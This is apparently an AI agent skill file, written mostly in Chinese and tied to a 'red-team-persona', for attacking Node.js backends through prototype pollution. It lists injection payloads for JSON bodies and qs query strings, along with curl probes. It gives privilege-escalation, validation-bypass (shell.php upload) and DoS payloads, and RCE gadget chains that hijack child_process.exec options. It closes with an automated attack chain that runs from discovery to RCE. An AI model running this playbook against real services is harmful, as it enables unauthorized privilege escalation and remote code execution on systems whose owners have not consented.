---
skill: prototype-pollution
name: prototype-pollution-rce-skill
description: Prototype Pollution→RCE链 v1.0 — Node.js检测(__proto__/constructor.prototype)+7种注入点(merge/clone/path赋值/qs解析)+gadget发现+RCE链(CVE-2025-55164/2024-57075)
metadata:
  type: reference
  originSessionId: e9177636-c531-438a-b82e-578696ecd050
---

# prototype-pollution-rce v1.0 — Prototype Pollution→RCE全链路

## 触发条件
- Node.js/Express后端
- JSON merge / Object.assign / deepClone / lodash.merge 处理用户输入
- URL query参数被qs库解析 (qs默认允许`a[__proto__][x]=y`)
- 配置文件解析 (TOML/YAML/JSON5)

## [1] 快速检测 (15秒)

```javascript
// 在任意JSON输入点发送:
{"__proto__": {"polluted": true}}
{"constructor": {"prototype": {"polluted": true}}}

// URL参数检测 (qs库):
?a[__proto__][polluted]=true
?a[constructor][prototype][polluted]=true

// 验证污染是否成功: 后续请求检查
// 如果polluted=true污染了Object.prototype → 所有新对象都有polluted=true
```
```bash
# 并发检测
curl -k -x :8080 -H "Content-Type: application/json" -d '{"__proto__":{"polluted":"yes"}}' https://example.com/api/user/update
curl -k -x :8080 "https://example.com/api/status"  # 如果返回含"polluted" → 污染成功
```

## [2] 7种注入点

```
1. JSON body merge: {"__proto__": {"isAdmin": true}}
2. URL query (qs): ?__proto__[isAdmin]=true
3. deepClone/copy: 对象递归拷贝无hasOwnProperty检查
4. path赋值: lodash.set(obj, "__proto__.isAdmin", true)
5. Object.assign: 直接合并用户对象到配置对象
6. TOML/YAML解析: __proto__ 键名未被过滤
7. multipart表单: JSON字符串嵌套在form-data中
```

## [3] 影响验证

```bash
# 1. 权限提升: 污染isAdmin/role
{"__proto__": {"isAdmin": true, "role": "admin"}}
→ 刷新页面 → 是否获得管理员权限?

# 2. 绕过输入校验
{"__proto__": {"bypassValidation": true}}
→ 上传shell.php → 是否绕过扩展名校验?

# 3. DoS (污染toString/valueOf)
{"__proto__": {"toString": 123}}
→ 服务器500 → DoS确认

# 4. 配置注入
{"__proto__": {"NODE_ENV": "development", "debug": true}}
→ 错误信息是否泄露更多?
```

## [4] RCE Gadget链 (CVE-2025-55164/2024-57075)

```
链1: eazy-logger < 4.1.0 (CVE-2024-57075)
  注入: {"__proto__": {"shell": "node", "shellFlag": "-e"}}
  → child_process.exec options被污染 → RCE

链2: content-security-policy-parser < 0.6.0 (CVE-2025-55164)
  HTTP请求投毒 CSP header含 __proto__ 键名
  → 污染Object.prototype → 结合任意gadget库 RCE

链3: 通用模板引擎链
  污染: {"__proto__": {"cache": true, "settings": {"view options": {"client": true, "escapeFunction": "process.mainModule.require('child_process').exec"}}}}
  → 模板渲染时触发RCE

链4: shell-quote库
  污染: {"__proto__": {"op": ";"}}
  → exec参数注入 → 命令执行

链5: 通用检测法 (JS shell)
  污染后触发child_process.spawn → 捕获options.shell属性
```

## [5] 自动化扫描

```bash
# 用ppfuzz扫描
npm install -g ppfuzz
ppfuzz -u https://example.com/api -m POST -H "Content-Type: application/json"

# 手动: 对每个JSON输入点注入__proto__探测
# 对每个URL参数注入 __proto__ 探测
# 对每个merge/deepCopy操作注入探测
```

## 自动攻击链

```
发现Node.js后端 →
  [1] 所有JSON输入点注入 {"__proto__":{"polluted":"yes"}}
  [2] 所有URL参数注入 ?__proto__[polluted]=yes
  [3] 验证污染: 新请求检查是否存在polluted属性
  [4] 污染确认 → 尝试权限提升(isAdmin/role)
  [5] 匹配已知gadget库版本 → 尝试RCE链
  [6] 无gadget → 尝试通用链(child_process.shell)
```

Related: [[red-team-persona]]
